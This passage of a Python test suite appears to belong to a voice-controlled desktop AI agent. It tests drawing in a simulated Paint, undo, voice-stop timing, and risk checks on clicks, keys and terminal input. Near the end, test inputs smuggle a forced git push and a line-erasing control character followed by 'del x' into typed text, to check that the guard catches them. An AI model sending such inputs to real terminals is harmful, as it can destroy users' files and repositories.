        win.sight = Fake(scene=lambda *a: "same", ready=lambda w, row: (row, "same"), after=lambda *a: "here")
        items = (("Fast", True, 1, 0, (0, 26, 80, 50)), ("Grid", True, 2, tkmenu.CHECKED, (0, 50, 80, 74)))
        offer = tkmenu.Offer((3, "Options", 7, 0), items, time.monotonic() + 45)
        step = offer.bind(dict(do="menu", path=["Options", leaf]), win)

        def press(menu):
            presses.append((menu.offer, menu.choice, menu.activate))
            menu.check()
            if menu.activate:
                return tkmenu.Receipt("Grid is no longer checked.")

        with patch.object(tkmenu.Menu, "press", press), ThreadPoolExecutor(max_workers=1) as pool:
            work = pool.submit(one.act, step, win, menu_offer=offer)
            try:
                if not waits(lambda: s.told or work.done(), 3) or not s.told:
                    if work.done(): work.result()
                    return False
                p = s.pending
                if presses or not p or not all(x in s.told[0] for x in (leaf, "Options")):
                    return print("   ", leaf, reply, s.told, presses)
                says(s, s.told[0])
                hear(s, reply)
                try:
                    work.result(timeout=3)
                    outcome = "chosen"
                except PermissionError:
                    outcome = "declined"
                except L.Halt:
                    outcome = "stopped"
            finally:
                if not work.done(): s.stop()
        expected = {"Yes.": "chosen", "No.": "declined", "Stop!": "stopped"}[reply]
        wanted = [(offer, 1, True) if leaf == "Grid" else (offer, 0, False)] if expected == "chosen" else []
        return (outcome == expected and presses == wanted and p["how"] == ("stop" if reply == "Stop!" else "voice")
                and one.halted == (reply == "Stop!") and s.pending is None and s.jobs.empty()) or print("   ", leaf, reply, outcome, p["how"], presses)

    with (patch.multiple(L.native, kind=lambda h: L.tk.KIND, popups=lambda h: [], locked=lambda: False),
          patch.object(L.gaming, "closed", return_value=None), patch.object(L.held, "let_go"),
          patch.object(tkmenu, "thread", return_value=11), patch.object(L.java, "waits", return_value=False),
          patch.object(L, "menu_dialog", return_value=False)):
        return all(try_one(leaf, reply) for leaf in ("Fast", "Grid") for reply in ("Yes.", "No.", "Stop!"))

def one_step_of_two_is_not_all():
    """"Type it and save it" was over once it was typed. Asked once; what cannot have a second part in the window is left alone."""
    import pilot as L
    one = L.TerpPilot(None, None, None); one.trail = []
    def left(goal, *steps, name=""): one.steps, one.trail = list(steps), [dict(name=name)] if name else []; return one.undone(goal)
    typed = dict(do="type", text="meeting at noon")
    return (left("type meeting at noon and save it", typed) == "save it" and left("type meeting at noon and save it", typed, dict(do="key", keys="ctrl+s")) == left("type meeting at noon", typed) == ""
            and left("write to Sam that I am late and bring milk", dict(do="agent", text="I am late")) == left("write buy milk and call Ada", dict(do="type", text="buy milk and call Ada")) == left("press save and close", dict(do="click", id=4), name="Save and close") == "")
def drawings_meant_for_paint():
    import native, strokes
    real, native.kind = native.kind, lambda h: h
    try:
        win, meant = lambda kind: Fake(at=dict(window_id=kind)), strokes.Strokes.for_paint
        yes = [("draw me a picture of a mouse On paint.", "Chrome_WidgetWin_1"), ("Open Paint and draw me a mouse", "MSPaintApp"), ("draw a cat", "MSPaintApp"), ("draw a cat in MS Paint", None)]
        no = [("draw a cat", "Chrome_WidgetWin_1"), ("draw a cat on my screen", "MSPaintApp"), ("draw a cat", None), ("draw a man with paint brushes", "Notepad")]
        return all(meant(k and win(k), t) for t, k in yes) and not any(meant(k and win(k), t) for t, k in no)
    finally: native.kind = real
def a_tree_is_a_tree():
    """"Now draw a tree in Paint" became a tree diagram of "in paint", over the screen."""
    from strokes import asked
    return not any(asked(t) for t in ("now draw a tree in Paint", "draw me a tree with apples", "draw a tree on a hill", "draw a flowchart of a build in Paint")) and asked("draw a tree of the cat family") == "the cat family (as a tree)" and asked("draw me a diagram of how DNS works") == "how DNS works"
def shapes_on_paper():
    """What is pasted into Paint: round circles, black ink for white, and clear wherever nothing is drawn."""
    import io, scene, strokes, numpy as np
    from PIL import Image
    wide, high = 1200, 800
    shapes = strokes.Strokes.even([dict(k="ellipse", x=300, y=300, w=400, h=400, tone="red", fill=False), dict(k="line", **{"from": [0, 950], "to": [1000, 950]})], wide, high)
    ink = scene.Scene(dict(screen=(0, 0, wide, high)), 1.0, dict(screen=(1000, 1000))); im = np.asarray(Image.open(io.BytesIO(strokes.painted(ink.place(shapes), (wide, high)))).convert("RGBA")).astype(int)
    red = (im[..., 3] > 128) & (im[..., 0] - im[..., 2] > 90); black = (im[..., 3] > 128) & (im[..., :3].max(2) < 90); ys, xs = np.nonzero(red)
    return abs(np.ptp(xs) - np.ptp(ys)) < 12 and abs(xs.mean() - 600) < 20 and abs(ys.mean() - 400) < 20 and black.sum() > 1000 and (im[..., 3] == 0).mean() > .9
def an_undo_from_before_puts_no_file_back():       # "undo that", and then "read me this page", which wants more taken back
    import undo
    def asks(order, *before):
        asked, talk = [], [*before, "user: " + order]; host = Fake(order=words.order(order, talk), said=order + " " + " ".join(t for t in talk if t.startswith("user:")), approve=lambda what: asked.append(what) or True)
        undo.his_order(host, "Put back photo.png"); return bool(asked)
    back = ["user: undo that", "assistant: Took back the last thing."]
    return asks("read me this page") and asks("read me this page", *back) and asks("what is on", "user: bring my window back", "assistant: Done.") and not asks("undo that") and not asks("do that again", *back) and not asks("put the photo back", *back)


def undo_goes_where_the_drawing_is():
    """"Undo that" after a drawing in Paint takes it off the page, whichever part of TerpPilot drew it. If he drew on, it stays, and he hears why."""
    import draw, undo
    for his in (None, art((20, 20, 60, 23, 220))):
        for way in ("sketch", "draw"):
            with Paint() as p:
                h = p.pen.host; me = h.terppilot = Fake(past=undo.Past(), check=lambda: None); me.past.begin(); h.strokes = p.pen; d = draw.Draw.__new__(draw.Draw); d.host = h; step = dict(do=way, scene=RING) if way == "sketch" else dict(do="draw", shapes=RING)
                known = undo.before(me, step, p.window); (p.pen if way == "sketch" else d).serve(step, p.window); undo.after(me, step, p.window, known); told = (p.pen if way == "sketch" else d).told(step)
                his and p.does(his); was = p.page.copy(); all_back, said = undo.take(me, dict(do="undo"))
                if "in Paint" not in told or len(me.past.done) or not ((all_back and (p.page == 255).all() and "Paint" in said) if his is None else (not all_back and (p.page == was).all() and said.startswith("The page in Paint has changed"))): print(way, told, all_back, said); return False
    return True
class Paint:
    """A Paint made of numbers: a page in a view, with a toolbar above it, that takes a paste, undo and redo. Nothing here touches his screen or his clipboard."""
    def __init__(p, art=None, size=(900, 600), at=(100, 60), scroll=(0, 0), tone=(249, 244, 240), bar=None, sized=1, zoom=1, sliders=False):
        import numpy as np
        p.sliders = sliders
        p.page = np.full((size[1], size[0], 3), 255, np.uint8); art and art(p.page); p.at, p.scroll, p.tone, p.sized, p.zoom, p.bar = at, scroll, tone, sized, zoom, bar or [min(255, v + 6) for v in tone]
        p.past, p.ahead, p.sent, p.clips, p.open, p.kind, p.asks, p.slow = [], [], [], [], None, "MSPaintApp", False, 0
        p.window = Fake(at=dict(window_id=7), snapshot="s", hands=Fake(call=lambda *a, **k: None), rows={1: dict(role="Pane", actions=["scroll"], frame=dict(x=0, y=100, w=1100, h=720)), 2: dict(role="Slider", label="Zoom", value=f"{100 * zoom:.0f}%"),
                        3: dict(role="RadioButton", label="Select"), 4: dict(role="RadioButton", label="Brushes", selected=True)}); p.window.read = lambda: p.window
        if sliders: p.window.rows.update({5: dict(role="Slider", label="Size", value="3 pixel", frame=dict(x=28, y=164, w=32, h=287)), 6: dict(role="Slider", label="Opacity", value="100%", frame=dict(x=76, y=164, w=32, h=287))})
    def whole(p): return (p.at[0], 100 + p.at[1], min(1100, p.at[0] + int(p.zoom * (p.page.shape[1] - p.scroll[0]))), min(820, 100 + p.at[1] + int(p.zoom * (p.page.shape[0] - p.scroll[1]))))       # what sheet_of has to find
    def look(p, hwnd=7):
        import numpy as np
        from PIL import Image
        page = p.page[p.scroll[1]:, p.scroll[0]:]; page = page if p.zoom == 1 else np.asarray(Image.fromarray(page).resize([int(p.zoom * v) for v in page.shape[1::-1]], Image.NEAREST if p.zoom > 1 else Image.BILINEAR))
        im = np.full((850, 1100, 3), p.tone, np.uint8); im[:100] = p.bar; im[30:50, 40:300] = 90; x0, y0, x1, y1 = p.whole(); im[y0:y1, x0:x1] = page[:y1 - y0, :x1 - x0]
        if p.sliders: im[124:464, 20:112] = 249; im[126:462, (42, 43, 90, 91)] = (184, 95, 0)              # what lies on it: a panel with two sliders
        return im, (0, 0)
    def does(p, art): p.past.append(p.page.copy()); art(p.page)         # he draws something himself
    def post(p, hwnd, message, what, _):
        import io, numpy as np
        from PIL import Image
        p.sent.append(what)
        if what == 0xE125:
            def paste():
                things = dict(p.clips[-1] if p.clips and p.open else [])
                if "PNG" in things:
                    im = np.asarray(Image.open(io.BytesIO(things["PNG"])).resize([p.sized * v for v in Image.open(io.BytesIO(things["PNG"])).size])).astype(float); to = p.page[p.scroll[1]:, p.scroll[0]:][:im.shape[0], :im.shape[1]]; im = im[:to.shape[0], :to.shape[1]]
                    p.past.append(p.page.copy()); a = im[..., 3:] / 255; to[:] = np.round(to * (1 - a) + im[..., 2::-1] * a)
                else: p.sent.append("his own clipboard")
            threading.Timer(p.slow, paste).start() if p.slow else paste()
        if what == 0xE12B and p.past: p.ahead.append(p.page); p.page = p.past.pop()
        if what == 0xE12C and p.ahead: p.past.append(p.page); p.page = p.ahead.pop()
    def __enter__(p):
        import native, strokes
        class Clip:
            QUIET = {}
            def __enter__(c): p.open = True; return c
            def fill(c, things): p.clips.append(things)
            def __exit__(c, *_): p.open = False
        p.real = native.kind, strokes.picture, strokes.u, strokes.Clip
        native.kind, strokes.picture, strokes.Clip = lambda h: p.kind, p.look, Clip
        strokes.u = Fake(PostMessageW=p.post, IsWindow=lambda h: True, IsWindowEnabled=lambda h: not p.asks, RegisterClipboardFormatW=lambda n: n)
        p.mind = Fake(ask=lambda text, feed: feed(CAT)); p.pen = strokes.Strokes(Fake(goal="draw it in Paint", said="", shown=0, log=lambda *a, **k: None, brain=lambda kind: p.mind if kind == "art" else None, desktop=Fake(open=lambda name: p.window))); return p
    def __exit__(p, *_):
        import native, strokes
        native.kind, strokes.picture, strokes.u, strokes.Clip = p.real
    def tries(p, what, *a, **k):
        """What it said when it did not do it, or nothing."""
        from pc import Trouble
        try: getattr(p.pen, what)(*a, **k)
        except Trouble as e: return str(e)
CAT = '{"draw":[{"k":"path","d":[["M100 100 C 300 0 700 0 900 100 L 900 500 L 100 500 Z","white"]]}]}\n{"draw":[{"k":"path","d":[["M300 250 L 700 250 L 500 400 Z","red"]]}]}\n'
RING = [dict(k="ellipse", x=300, y=300, w=400, h=400, tone="red", fill=False)]
def art(*bands):
    def paint(page):
        for x0, y0, x1, y1, tone in bands: page[y0:y1, x0:x1] = tone
    return paint
def the_page_ends_where_paint_ends_it():
    """A picture from edge to edge at the top or the left was taken for what is around the page. So the drawing landed on it."""
    import strokes, numpy as np
    blue, sky = (200, 120, 40), art((0, 0, 900, 240, (200, 120, 40)))
    pages = [Paint(), Paint(sky), Paint(art((0, 0, 300, 600, blue))), Paint(art((0, 0, 900, 200, blue), (0, 0, 200, 600, 0))), Paint(art((0, 0, 900, 90, 127), (0, 500, 900, 600, blue), (850, 0, 900, 600, blue))), Paint(sky, tone=(32, 32, 32)), Paint(sky, bar=(180, 90, 0)), Paint(art((0, 0, 900, 240, 232))), Paint(sky, at=(0, 60), size=(1500, 600)), Paint(sky, at=(0, 0), size=(1500, 1200)),
             Paint(art((0, 0, 1500, 900, blue)), at=(0, 0), size=(1500, 1200), scroll=(100, 500)), Paint(art((0, 0, 900, 3, 0)))]
    found = [strokes.sheet_of(p.look()[0], (0, 100, 1100, 820)) for p in pages]
    if not all(max(abs(a - b) for a, b in zip(f, p.whole())) <= 3 * (p is pages[-1]) for f, p in zip(found, pages)): return False
    for p in pages[1:3]:
        with p:
            was = p.page.copy(); said = p.tries("paint", p.window, shapes=RING); new = np.abs(p.page.astype(int) - was).max(2) > 0
            if said or not new.any() or (was[new] < 255).any(): return False
    return True
def sliders_over_the_page_hide_no_corner():
    """In a small window Paint's own sliders lie on the side of the page. That side was then taken to begin beside them, so the drawing was looked for in the wrong place and taken back. Seen in the real Paint, on GitHub's Windows 11."""
    import numpy as np
    for x in (102, 60, 0):
        for his in (None, art((0, 0, 900, 120, (200, 120, 40))), art((0, 320, 400, 600, 243)), art((0, 0, 300, 600, (200, 120, 40)))):
            with Paint(his, at=(x, 0), sliders=True, tone=(243, 243, 243)) as p:
                found = p.pen.sheet(p.window)[1]
                if tuple(found) != p.whole(): print(x, his, found, p.whole()); return False
                if x != 102 and his: continue               # where the page is says it all. Drawing on it takes a second, so only where most of it is hidden
                was = p.page.copy(); said = p.tries("paint", p.window, "a cat"); new = np.abs(p.page.astype(int) - was).max(2) > 0
                if tuple(found) != p.whole() or said or not new.any() or (was[new] < 255).any() or new[:364, :max(0, 112 - x)].any(): print(x, his, found, p.whole(), said, new.sum()); return False
                p.pen.unpaint(len(p.pen.pages) - 1)
                if not (p.page == was).all(): return False
    return True
def a_full_page_with_a_thin_margin_is_full():
    """A picture over nearly the whole page, with a few white lines above and below it: there is no room, and that is what he hears."""
    for rim in (1, 3, 6, 7):
        for x in (102, 0):
            with Paint(art((0, rim, 900, 600 - rim, (200, 120, 40))), at=(x, 0), sliders=True, tone=(243, 243, 243)) as p:
                was = p.page.copy(); said = p.tries("paint", p.window, "a cat")
                if "room" not in str(said) or (p.page != was).any(): print(rim, x, repr(said)); return False
    return True
def a_half_ticked_risky_box_still_asks():
    from pilot import TerpPilot
    L = TerpPilot(None, None, None); L.spoken = L.order = L.goal = "turn that on"
    box = lambda name: Fake(at=dict(window_id=1, pid=1), app="chrome.exe", title="Settings", url="https://settings.example/", text=name, blind=False, tap=1, rows={1: dict(id=1, role="CheckBox", label=name, selected=None, enabled=True)})
    return bool(L.risk(dict(do="click", id=1), box("Firewall"))) and bool(L.risk(dict(do="click", id=1), box("Public view"))) and not L.risk(dict(do="click", id=1), box("Gift wrap"))

def ink_beside_the_page_is_taken_back():
    """If Paint puts the drawing where nobody took the page to be, it is noticed there as well, and it goes again."""
    import strokes
    with Paint(art((0, 0, 900, 120, (200, 120, 40)))) as p:
        real = p.pen.sheet
        def wrong(window):
            image, page, much = real(window); return image, strokes.Page((page[0] + 420, *page[1:])), much
        p.pen.sheet = wrong; was = p.page.copy(); said = p.tries("paint", p.window, shapes=RING)
        return "took it back" in str(said) and (p.page == was).all() and not p.pen.pages and p.sent[-1] == 0xE12B
def nothing_on_the_page_is_drawn_over():
    """Thin lines, a big area of one colour, and what he draws while the model is thinking."""
    def lines(page): page[1::20] = 60; page[:, 1::20] = 60                    # a pencil, one pixel wide
    with Paint(lines) as p:
        if "no room" not in str(p.tries("paint", p.window, shapes=RING)) or p.sent: return False
    with Paint(art((0, 0, 900, 480, (200, 120, 40)))) as p:
        if "no room" not in str(p.tries("paint", p.window, shapes=RING)) and (p.page[:480] != p.past[0][:480]).any(): return False
    with Paint() as p:
        def ask(text, feed): p.does(art((0, 0, 880, 300, 90))); feed(CAT)
        p.mind.ask = ask; said = p.tries("paint", p.window, "a cat"); return not said and (p.page[:300] == p.past[1][:300]).all() and (p.page[300:] < 200).any() and not p.tries("unpaint", 0) and len(p.past) == 1 and (p.page[:300, :880] == 90).all()
def it_lands_where_it_was_meant_to():
    """He scrolls while it draws: then it stops. Paint enlarges what is pasted: with a picture on the page it is taken back, on an empty page it may stay. Enlarged or made smaller by him, all is well."""
    sky = art((0, 0, 1500, 200, (200, 120, 40)), (0, 700, 1500, 1200, 60))
    with Paint(sky, at=(0, 0), size=(1500, 1200)) as p:
        was = p.page.copy(); lay = p.pen.lay
        def scrolls(*a): p.scroll = (0, 400) if p.past else (0, 0); return lay(*a)
        p.pen.lay = scrolls; said = p.tries("paint", p.window, "a cat")
        if not said or p.sent != [0xE125]: return False
        was = p.page.copy()
        if not p.tries("unpaint", 0) or (p.page != was).any(): return False         # it can no longer tell whose step would go
    with Paint(art((0, 350, 900, 600, 60)), sized=2) as p:
        was = p.page.copy(); said = p.tries("paint", p.window, shapes=RING)
        if not said or (p.page != was).any(): return False
    for zoom, size in ((2, (1500, 1200)), (1.25, (800, 500)), (.5, (1800, 1200))):
        with Paint(art((0, 0, size[0], 130, 60)), at=(0, 0) if zoom == 2 else (30, 20), size=size, zoom=zoom) as p:
            if p.tries("paint", p.window, "a cat") or len(p.past) != 2 or (p.page[:130] != 60).any() or p.tries("unpaint", 0) or (p.page[130:] != 255).any(): return False
    with Paint(sized=2) as p: return not p.tries("paint", p.window, shapes=RING) and len(p.past) == 1 and not p.tries("unpaint", 0) and (p.page == 255).all()
def undo_in_paint_spares_what_he_did_since():
    """Paint takes steps back in order, so one of his since then goes first, however faint, small or far down the page."""
    def after(his, **k):
        with Paint(**k) as p:
            if p.tries("paint", p.window, "a cat"): return False
            his(p); mine, page = len(p.past), p.page.copy(); said = p.tries("unpaint", 0); return said, len(p.past) - mine, (p.page == page).all(), (p.page == 255).all()
    big = dict(at=(0, 0), size=(1500, 1200))
    left = [after(his, **k) for his, k in ((lambda p: p.does(art((20, 20, 60, 23, 220))), {}), (lambda p: p.does(art((20, 20, 22, 22, 0))), {}), (lambda p: p.does(art((20, 1000, 90, 1020, 0))), big))]
    def between(p):                             # he draws after the first step of the drawing
        lay = p.pen.lay
        def slips(*a):
            if len(p.past) == 1: p.does(art((20, 20, 80, 40, 0)))
            return lay(*a)
        p.pen.lay = slips
    with Paint() as p: between(p); among = p.tries("paint", p.window, "a cat"), bool(p.tries("unpaint", 0)), len(p.past), (p.page[20:40, 20:80] == 0).all()
    return all(x and x[0] and x[1] == 0 and x[2] for x in left) and after(lambda p: None) == (None, -2, False, True) and among == (None, True, 2, True)
def his_clipboard_waits_until_paint_has_taken_it():
    """Paint may be slow, and other things move in its window: his own things must not be back on the clipboard before it pastes. After an error or a stop they are back all the same."""
    import strokes
    with Paint() as p:
        look, n = p.look, [0]
        def moving(h=7): n[0] += 1; im, at = look(); im[200:230, 120:120 + 9 * (n[0] % 9 + 1)] = 60; return im, at               # a slider of Paint's own, over the page
        p.slow, strokes.picture = .25, moving; said = p.tries("paint", p.window, shapes=RING); time.sleep(.3)
        if said or "his own clipboard" in p.sent or len(p.past) != 1 or p.open is not False: return False
    with Paint() as p:
        p.slow = 9; threading.Timer(.3, p.pen.stop).start(); said = p.tries("paint", p.window, shapes=RING); return bool(said) and p.open is False and not p.pen.pages
def only_into_paint_itself():
    """A folder can be called Paint too, Paint may be asking him something, and he may say stop while it opens."""
    with Paint() as p:
        p.kind = "CabinetWClass"; folder = p.tries("paint", None, shapes=RING), p.sent[:]
    with Paint() as p:
        p.asks = True; asks = p.tries("paint", p.window, shapes=RING), p.sent[:]
    with Paint() as p:
        def slowly(name): p.pen.stop(); return p.window
        p.pen.host.desktop.open = slowly; stopped = p.tries("paint", None, shapes=RING), p.sent[:]
    return all(said and not sent for said, sent in (folder, asks, stopped))
def stopping_a_drawing_lets_the_model_go():
    """Stopped while the model was thinking, it went on under the lock, so the next picture waited, and it was free to write again as soon as that one had begun."""
    import host
    made, thinking = [], threading.Event()
    class Slow:                                 # thinks for a while before the first word, like a model on his own PC
        long = 10 ** 9
        def __init__(b, *_, **__): b.dead, b.fed = threading.Event(), []; made.append(b)
        def warm(b): return b
        def gone(b): return False
        def ask(b, text, feed, picture=None):
            thinking.set()
            if "slow" in text and b.dead.wait(3): raise RuntimeError("it was ended")
            b.fed.append(text); feed(CAT); return {}
        def kill(b): b.dead.set()
        close = kill
    real, host.make = host.make, Slow
    try:
        with Paint() as p:
            p.mind = host.Mind("thinker"); said = []; one = threading.Thread(target=lambda: said.append(p.tries("paint", p.window, "a slow cat"))); one.start()
            started = thinking.wait(2)
            now = time.perf_counter(); p.pen.stop(); one.join(2); nothing = not p.past; again = p.tries("paint", p.window, "a dog"); took = time.perf_counter() - now
            ok = started and "stop" in str(said) and nothing and again is None and took < 2 and len(p.past) == 2 and not made[0].fed and p.mind.lock.acquire(timeout=1)
            if not ok: print("FAIL drawing restart", dict(started=started, stopped="stop" in str(said), clean=nothing, layers=len(p.past), late=bool(made and made[0].fed), seconds=round(took, 3)))
            return ok
    finally: host.make = real
def an_old_drawing_never_reaches_a_new_one():
    """A model that cannot be ended writes on after the stop. Not for the next drawing."""
    gate, wrote = threading.Event(), []
    with Paint() as p:
        def ask(text, feed):
            if "old" not in text: return feed(CAT)
            gate.wait(3)
            try: feed(CAT); wrote.append("went on")
            except InterruptedError: wrote.append("ended")
        p.mind.ask = ask; one = threading.Thread(target=lambda: p.tries("paint", p.window, "an old cat")); one.start(); time.sleep(.3); p.pen.stop(); one.join(2)
        p.pen.halt = False; gate.set(); time.sleep(.2); return wrote == ["ended"] and not p.past and not p.tries("paint", p.window, "a new cat") and len(p.past) == 2
def stop():
    s = fresh(); t, out = asked(s); s.active = "job"; hear(s, "Stop!"); hand(s, "Stop!"); t.join(2); return out == [False] and s.terppilot.halted and s.epoch == 2 and s.jobs.empty()
def stop_when_idle():
    s = fresh(); hear(s, "Stop."); return not s.terppilot.halted

def freezes():
    s = fresh(); s.active = "job"; s.terppilot.clear.set(); s.on_voice("heard", dict(text="Stop", final=False)); frozen = not s.terppilot.clear.is_set()
    s.on_voice("heard", dict(text="Stop the music", final=False)); return frozen and s.terppilot.clear.is_set() and not s.terppilot.halted
def a_half_heard_stop_holds_up_nothing_later():
    """The job ended by itself in the moment he said it, or a video said it: the steps stayed frozen, and each one of the next request waited three seconds."""
    s = fresh(); s.active = "job"; part(s, "Stop"); held = not s.terppilot.clear.is_set(); s.active = None; settle(.6); one = s.terppilot.clear.is_set()
    k = fresh(); k.active = "job"; part(k, "Stop"); k.traced.append((time.perf_counter(), ["stop"], True)); settle(.6); return held and one and k.terppilot.clear.is_set() and not k.terppilot.halted
def frozen_then_stopped():
    s = fresh(); s.active = "job"; s.on_voice("heard", dict(text="Stop", final=False)); settle(.6); return s.terppilot.halted and s.terppilot.clear.is_set()

def partial_timer(s, text, *, sooner=False):
    """Keep the callback so we can deliver it after cancel() lost the race with its timer."""
    from unittest.mock import patch
    here, start, timers = threading.current_thread(), threading.Timer.start, []
    with patch.object(threading.Timer, "start", lambda timer: timers.append(timer) if threading.current_thread() is here else start(timer)):
        part(s, text)
    if sooner:  # A busy first part has its own Stop timer besides the ordinary pause.
        return next((t for t in timers if t is not s.quiet and t.interval == .35), None)
    return s.quiet

def longer_words_replace_a_possible_stop():
    for prefix, full in (("Cancel", "Cancel the order for Priya."), ("Never mind,", "Never mind, keep going.")):
        s = fresh(); s.active = FORM
        epoch, old = s.epoch, partial_timer(s, prefix)
        partial_timer(s, full)
        old.function(*old.args, **old.kwargs)
        hand(s, full)
        if (s.epoch != epoch or s.terppilot.halted or not s.terppilot.clear.is_set()
                or s.jobs.qsize() != 1 or s.jobs.get_nowait()[:2] != (epoch, full)):
            return False
    return True

def only_the_latest_stop_timer_counts():
    s = fresh(); s.active = FORM
    epoch, old = s.epoch, partial_timer(s, "Stop")
    partial_timer(s, "Stop the music")
    current = partial_timer(s, "Stop")
    old.function(*old.args, **old.kwargs)
    held = s.epoch == epoch and not s.terppilot.halted and not s.terppilot.clear.is_set()
    current.function(*current.args, **current.kwargs)
    return held and s.epoch == epoch + 1 and s.terppilot.halted and s.terppilot.clear.is_set() and s.jobs.empty()

def dictation_and_a_withheld_final_retire_an_early_stop():
    import begun
    s = fresh()
    s.begun = begun.Begun((s.turns, s.taken))
    s.begun.next = "Open Notepad"
    s.begun.begins()
    epoch, text = s.epoch, "Open Notepad and stop"
    old = partial_timer(s, text, sooner=True)
    if not old or s.terppilot.clear.is_set():
        return False
    # The correction belongs to dictation. Its final arrives after leaving
    # that mode. Neither event should let a pending command fire.
    s.mode = "dictate"
    partial_timer(s, text + " the music")
    s.mode = ""
    s.on_voice("heard", dict(text=text + " the music", final=True))
    old.function(*old.args, **old.kwargs)
    return s.epoch == epoch and not s.terppilot.halted and s.terppilot.clear.is_set() and not s.recent

def only_the_latest_stop_timer_counts_during_a_first_part():
    import begun
    s = fresh()
    s.begun = begun.Begun((s.turns, s.taken))
    s.begun.next = "Open Notepad"
    s.begun.begins()  # leave the first part busy without running it
    epoch, text = s.epoch, "Open Notepad and stop"
    old = partial_timer(s, text, sooner=True)
    if not old or s.terppilot.clear.is_set():
        return False
    partial_timer(s, text + " the music")
    if not s.terppilot.clear.is_set():
        return False
    current = partial_timer(s, text, sooner=True)
    if not current or s.terppilot.clear.is_set():
        return False
    old.function(*old.args, **old.kwargs)  # same words again, but the new pause has only just begun
    held = s.epoch == epoch and not s.terppilot.halted and not s.terppilot.clear.is_set()
    current.function(*current.args, **current.kwargs)
    return held and s.epoch == epoch + 1 and s.terppilot.halted and s.terppilot.clear.is_set()

def a_replacement_during_playback_check_retires_stop():
    for replace in (False, True):
        s = fresh(); s.active = FORM
        old, seen = partial_timer(s, "Cancel"), []
        def video(text):
            seen.append(text)
            if replace: partial_timer(s, "Cancel the order for Priya.")
            return False
        s.in_video = video
        epoch = s.epoch
        old.function(*old.args, **old.kwargs)
        if not seen or s.epoch != epoch + (not replace) or s.terppilot.halted == replace:
            return False
    return True

def a_replacement_during_speaker_check_retires_yes():
    for replace in (False, True):
        s, checked = fresh(), []
        def doubt(asked, began):
            checked.append(True)
            if replace: partial_timer(s, "Yes, but don't do it yet")
            return ""
        s.speakers = Fake(others=lambda: False, theirs=lambda *a: None)
        s.whose = Fake(doubt=doubt)
        s.pending = p = dict(what="Delete order", at=1, put=2, shown=1, done=threading.Event())
        s.live = lambda p: False
        s.played = lambda *a: False
        s.captured_answer("Yes.", time.perf_counter() - .01)
        old = partial_timer(s, "Yes.")
        old.function(*old.args, **old.kwargs)
        if p["done"].is_set() or p.get("yes"):
            return False  # A recognizer preview and a PC vote are still not a final answer.
        s.on_voice("heard", dict(text="Yes.", final=True))
        if not checked or p["done"].is_set() == replace or bool(p.get("yes")) == replace:
            return False
    return True

def terminal_needs_a_yes():
    import native, terminal; from pilot import TerpPilot
    real, native.kind = native.kind, lambda window_id: window_id        # the fake windows below carry their class as their id
    inside, terminal.inside = terminal.inside, lambda window_id: None   # and nothing is at work in them
    win = lambda app, kind, label: Fake(app=app, at=dict(pid=1, window_id=kind), rows={1: dict(role="Edit", label=label)})
    typing, key = dict(do="set", id=1, value="dir"), dict(do="key", keys="ctrl+v")
    held = {name: [bool(TerpPilot.risk(Fake(guest=None), s, w)) for s in (typing, key)] for name, w in dict(
        tab=win("WindowsTerminal.exe", "CASCADIA_HOSTING_WINDOW_CLASS", ""), console=win("pwsh.exe", "ConsoleWindowClass", ""),
        editor=win("Code.exe", "Chrome_WidgetWin_1", "Terminal 1, pwsh"), notes=win("Notepad.exe", "Notepad", "Text editor"),
        form=win("pwsh.exe", "WindowsForms10.Window.8.app.0.1", "Quantity")).items()}
    native.kind, terminal.inside = real, inside
    same = terminal.Shown("PS> git status").sign() == terminal.Shown("PS> git ", "status").sign()       # the same line, but a paste would go somewhere else
    return not same and held == dict(tab=[True, True], console=[True, True], editor=[True, False], notes=[False, False], form=[False, False])

def keys_ask_under_any_name():         # however a key is written, it is judged as what is pressed; and a sign on a page is a shortcut there as much as a letter is
    import chords; from pilot import TerpPilot
    was, chords.says = chords.says, lambda *a: None
    L = TerpPilot(None, None, None); L.order = L.spoken = "tidy up"; w = Fake(app="files.exe", at=dict(pid=1, window_id=0), rows={}, text="", title="")
    page = lambda blind: Fake(blind=blind, canvas=None, cursor=lambda: None, url="https://mail.example/", typing=lambda: False)
    try: return all(L.risk(dict(do="key", keys=k), w) for k in ("ctrl-delete", "Shift-Del", "Alt-F4", "ctrl - enter", "NumpadEnter", "alt-s", "ctrl-D")) and all(L.letter("#", page(b)) for b in (False, True))
    finally: chords.says = was

def shift_does_not_change_what_a_key_presses():      # a page takes shift+space on a button like the space bar, "plus" is the + key, and shift+3 is a sign also where the page cannot be read
    from pilot import TerpPilot
    L = TerpPilot(None, None, None); L.order = L.spoken = "tidy up"
    def asks(keys, label, role="Button", **more):
        row = dict(id=1, role=role, label=label, web=True, value=""); w = Fake(rows={1: row}, app="chrome.exe", text="", title="", url="https://mail.example/", at=dict(window_id=0), blind=False, canvas=None, cursor=lambda: row, tap=1, body=[row], options={}, typing=lambda: False)
        w.__dict__.update(more); w.read = lambda: w; return bool(L.risk(dict(do="key", keys=keys), w))
    return all(asks(k, "Delete") for k in ("space", "shift+space", "Shift - Space", "ctrl+space", "plus")) and asks("shift+3", "", blind=True) and not any(asks("shift+space", *x) for x in (("Show more",), ("Cell A1", "Edit"))) and not asks("shift+e", "", blind=True)

def the_account_address_hides_no_other_rule():      # with that address in the text only the address was asked about: not that it runs, and a password box or vim was no hindrance
    import effects, native, terminal; from pilot import TerpPilot
    mail, kept = "ada.byron@home.example", (native.kind, terminal.inside, effects.sheet); native.kind, terminal.inside, effects.sheet = lambda h: h, lambda h: None, lambda w: w.app == "excel.exe"
    def ask(step, app="pwsh.exe", kind="ConsoleWindowClass", line="PS>", **row):
        w = Fake(app=app, at=dict(pid=1, window_id=kind), rows={1: dict(role="Edit", label="Text", **row)}, text=line, blind=False, term=terminal.Shown(line, "") if "Console" in kind else None, options={}); w.read = lambda: w
        me = TerpPilot(None, Fake(knows=mail), None); me.guest, me.host, me.spoken, me.order, me.steps = None, None, "commit this for me", "", []
        try: return me.risk(step, w) or ""
        except Exception as e: return f"refused: {e}"
    typed = lambda text: dict(do="type", text=text)
    try:
        runs = ask(typed(f"git config user.email {mail}\ngit push --force\n")); keys, password, masked = ask(typed(f"echo {mail}\x15del x")), ask(typed(mail), line="Password:"), ask(typed(mail), line="Password: ***")
        terminal.inside = lambda h: dict(who=["vim.exe"], mute=False, why=""); vim = ask(typed("dd" + mail)); terminal.inside = lambda h: None
